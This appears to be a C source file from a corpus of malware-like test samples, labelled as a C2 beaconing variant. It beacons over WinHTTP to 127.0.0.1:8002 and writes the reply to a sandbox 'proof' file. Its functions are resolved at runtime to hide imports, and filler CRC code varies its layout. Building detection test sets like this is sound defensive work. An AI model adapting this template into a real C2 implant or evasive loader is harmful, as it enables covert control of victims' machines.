// VARIANT: g6_03 | HTTPWinHTTP | Group: C2 Network & Exfiltration
// Technique: Synchronous HTTP Beaconing via WinHTTP (Dynamic Resolution)
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_03_http_winhttp_v1.exe g6_03_http_winhttp_v1.c

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "winhttp.lib")

/* ── Configuration constants ─────────────────────────────────────── */
#define C2_HOST_WIDE      L"127.0.0.1"
#define C2_PORT_NUM       8002
#define C2_PATH_WIDE      L"/beacon"
#define PROOF_FILE_PATH   "C:\\C1_Sandbox\\c1_proof.txt"
#define RESPONSE_CAPACITY 4096

/* ── Dynamically-resolved WinHTTP function pointer types ─────────── */
typedef HINTERNET (WINAPI *pfn_WinHttpOpen_t)(
    LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
typedef HINTERNET (WINAPI *pfn_WinHttpConnect_t)(
    HINTERNET, LPCWSTR, INTERNET_PORT, DWORD);
typedef HINTERNET (WINAPI *pfn_WinHttpOpenRequest_t)(
    HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR,
    const INTERNET_PORT*, DWORD);
typedef BOOL (WINAPI *pfn_WinHttpSendRequest_t)(
    HINTERNET, LPCWSTR, DWORD, LPVOID, DWORD, DWORD_PTR, DWORD_PTR);
typedef BOOL (WINAPI *pfn_WinHttpReceiveResponse_t)(HINTERNET, LPVOID);
typedef BOOL (WINAPI *pfn_WinHttpReadData_t)(
    HINTERNET, LPVOID, DWORD, LPDWORD);
typedef BOOL (WINAPI *pfn_WinHttpCloseHandle_t)(HINTERNET);

/* ── State machine phases ────────────────────────────────────────── */
enum beacon_phase {
    PHASE_INIT = 0,
    PHASE_SESSION_OPEN,
    PHASE_SERVER_CONNECT,
    PHASE_REQUEST_OPEN,
    PHASE_REQUEST_SEND,
    PHASE_RESPONSE_WAIT,
    PHASE_DATA_READ,
    PHASE_PROOF_WRITE,
    PHASE_COMPLETE,
    PHASE_ERROR
};

/* ── Auxiliary workload: CRC-32 (polynomial 0xEDB88320) ─────────── */
static unsigned long compute_crc32(const unsigned char *data, unsigned int len) {
    unsigned long crc = 0xFFFFFFFFUL;
    unsigned int i, j;
    for (i = 0; i < len; i++) {
        crc ^= (unsigned long)data[i];
        for (j = 0; j < 8; j++) {
            if (crc & 1UL)
                crc = (crc >> 1) ^ 0xEDB88320UL;
            else
                crc >>= 1;
        }
    }
    return crc ^ 0xFFFFFFFFUL;
}

/* ── Dynamic API resolver ────────────────────────────────────────── */
static int resolve_winhttp_apis(
    HMODULE hLib,
    pfn_WinHttpOpen_t          *fpOpen,
    pfn_WinHttpConnect_t       *fpConnect,
    pfn_WinHttpOpenRequest_t   *fpOpenReq,
    pfn_WinHttpSendRequest_t   *fpSendReq,
    pfn_WinHttpReceiveResponse_t *fpRecvResp,
    pfn_WinHttpReadData_t      *fpReadData,
    pfn_WinHttpCloseHandle_t   *fpClose)
{
    const char *sym_names[] = {
        "WinHttpOpen",
        "WinHttpConnect",
        "WinHttpOpenRequest",
        "WinHttpSendRequest",
        "WinHttpReceiveResponse",
        "WinHttpReadData",
        "WinHttpCloseHandle"
    };
    FARPROC addrs[7];
    int idx;

    for (idx = 0; idx < 7; idx++) {
        addrs[idx] = GetProcAddress(hLib, sym_names[idx]);
        if (!addrs[idx]) {
            fprintf(stderr, "[g6_03] Failed to resolve: %s\n", sym_names[idx]);
            return 0;
        }
    }

    *fpOpen      = (pfn_WinHttpOpen_t)          addrs[0];
    *fpConnect   = (pfn_WinHttpConnect_t)       addrs[1];
    *fpOpenReq   = (pfn_WinHttpOpenRequest_t)   addrs[2];
    *fpSendReq   = (pfn_WinHttpSendRequest_t)   addrs[3];
    *fpRecvResp  = (pfn_WinHttpReceiveResponse_t) addrs[4];
    *fpReadData  = (pfn_WinHttpReadData_t)      addrs[5];
    *fpClose     = (pfn_WinHttpCloseHandle_t)   addrs[6];
    return 1;
}

/* ── Main ────────────────────────────────────────────────────────── */
int main(void) {
    /* Dynamically-resolved function pointers */
    pfn_WinHttpOpen_t            fnOpen        = NULL;
    pfn_WinHttpConnect_t         fnConnect     = NULL;
    pfn_WinHttpOpenRequest_t     fnOpenReq     = NULL;
    pfn_WinHttpSendRequest_t     fnSendReq     = NULL;
    pfn_WinHttpReceiveResponse_t fnRecvResp    = NULL;
    pfn_WinHttpReadData_t        fnReadData    = NULL;
    pfn_WinHttpCloseHandle_t     fnClose       = NULL;

    /* WinHTTP handles — accessed via pointer indirection */
    HINTERNET hSession = NULL;
    HINTERNET hConnect = NULL;
    HINTERNET hRequest = NULL;
    HINTERNET *handle_chain[3];

    /* Response buffer with pointer indirection */
    char  response_buf[RESPONSE_CAPACITY];
    char *p_response  = response_buf;
    DWORD bytes_read  = 0;
    int   exit_code   = EXIT_FAILURE;
    enum beacon_phase phase = PHASE_INIT;
    int   winhttp_loaded = 0;
    HMODULE hWinHttp = NULL;

    /* Initialize handle chain for ordered cleanup */
    handle_chain[0] = &hSession;
    handle_chain[1] = &hConnect;
    handle_chain[2] = &hRequest;

    /* ── Load winhttp.dll and resolve all APIs dynamically ───────── */
    hWinHttp = LoadLibraryA("winhttp.dll");
    if (!hWinHttp) {
        fprintf(stderr, "[g6_03] LoadLibraryA(winhttp.dll) failed: %lu\n",
                GetLastError());
        goto cleanup;
    }
    winhttp_loaded = 1;

    if (!resolve_winhttp_apis(hWinHttp,
            &fnOpen, &fnConnect, &fnOpenReq,
            &fnSendReq, &fnRecvResp, &fnReadData, &fnClose)) {
        goto cleanup;
    }

    /* ── State machine: beacon lifecycle ─────────────────────────── */
    phase = PHASE_SESSION_OPEN;

    switch (phase) {
    case PHASE_SESSION_OPEN:
        hSession = fnOpen(
            L"C1WinHTTP/1.0",
            WINHTTP_ACCESS_TYPE_NO_PROXY,
            WINHTTP_NO_PROXY_NAME,
            WINHTTP_NO_PROXY_BYPASS,
            0);
        if (!hSession) {
            fprintf(stderr, "[g6_03] WinHttpOpen failed: %lu\n", GetLastError());
            goto cleanup;
        }
        /* Fall through */
    case PHASE_SERVER_CONNECT:
        hConnect = fnConnect(
            hSession,
            C2_HOST_WIDE,
            (INTERNET_PORT)C2_PORT_NUM,
            0);
        if (!hConnect) {
            fprintf(stderr, "[g6_03] WinHttpConnect failed: %lu\n", GetLastError());
            goto cleanup;
        }
        /* Fall through */
    case PHASE_REQUEST_OPEN:
        hRequest = fnOpenReq(
            hConnect,
            L"GET",
            C2_PATH_WIDE,
            NULL,
            WINHTTP_NO_REFERER,
            WINHTTP_DEFAULT_ACCEPT_TYPES,
            0);
        if (!hRequest) {
            fprintf(stderr, "[g6_03] WinHttpOpenRequest failed: %lu\n", GetLastError());
            goto cleanup;
        }
        /* Fall through */
    case PHASE_REQUEST_SEND:
        if (!fnSendReq(
                hRequest,
                WINHTTP_NO_ADDITIONAL_HEADERS, 0,
                WINHTTP_NO_REQUEST_DATA, 0,
                0, 0)) {
            fprintf(stderr, "[g6_03] WinHttpSendRequest failed: %lu\n",
                    GetLastError());
            goto cleanup;
        }
        /* Fall through */
    case PHASE_RESPONSE_WAIT:
        if (!fnRecvResp(hRequest, NULL)) {
            fprintf(stderr, "[g6_03] WinHttpReceiveResponse failed: %lu\n",
                    GetLastError());
            goto cleanup;
        }
        /* Fall through */
    case PHASE_DATA_READ:
        if (!fnReadData(hRequest, p_response,
                        (DWORD)(RESPONSE_CAPACITY - 1), &bytes_read)) {
            fprintf(stderr, "[g6_03] WinHttpReadData failed: %lu\n",
                    GetLastError());
            goto cleanup;
        }
        if (bytes_read == 0) {
            fprintf(stderr,
                    "[g6_03] Empty response from C2 server — no proof written\n");
            goto cleanup;
        }
        /* Fall through */
    case PHASE_PROOF_WRITE: {
        HANDLE hProofFile;
        DWORD  proof_bytes_written = 0;

        hProofFile = CreateFileA(
            PROOF_FILE_PATH,
            GENERIC_WRITE, 0, NULL,
            CREATE_ALWAYS,
            FILE_ATTRIBUTE_NORMAL,
            NULL);
        if (hProofFile == INVALID_HANDLE_VALUE) {
            fprintf(stderr, "[g6_03] CreateFileA proof failed: %lu\n",
                    GetLastError());
            goto cleanup;
        }

        WriteFile(hProofFile, p_response, (DWORD)bytes_read,
                  &proof_bytes_written, NULL);
        CloseHandle(hProofFile);

        /* Auxiliary workload: CRC-32 integrity check on received data */
        {
            unsigned long integrity_hash =
                compute_crc32((const unsigned char *)p_response,
                              (unsigned int)bytes_read);
            (void)integrity_hash; /* computed for layout normalization */
        }

        printf("[g6_03] WinHTTP beacon sent; %lu bytes received; "
               "proof written to %s\n",
               bytes_read, PROOF_FILE_PATH);
        exit_code = EXIT_SUCCESS;
        phase = PHASE_COMPLETE;
        break;
    }
    default:
        break;
    }

cleanup:
    /* Ordered handle teardown via pointer indirection chain */
    {
        int ci;
        for (ci = 2; ci >= 0; ci--) {
            if (*(handle_chain[ci])) {
                fnClose(*(handle_chain[ci]));
                *(handle_chain[ci]) = NULL;
            }
        }
    }

    if (winhttp_loaded && hWinHttp) {
        FreeLibrary(hWinHttp);
    }

    return exit_code;
}
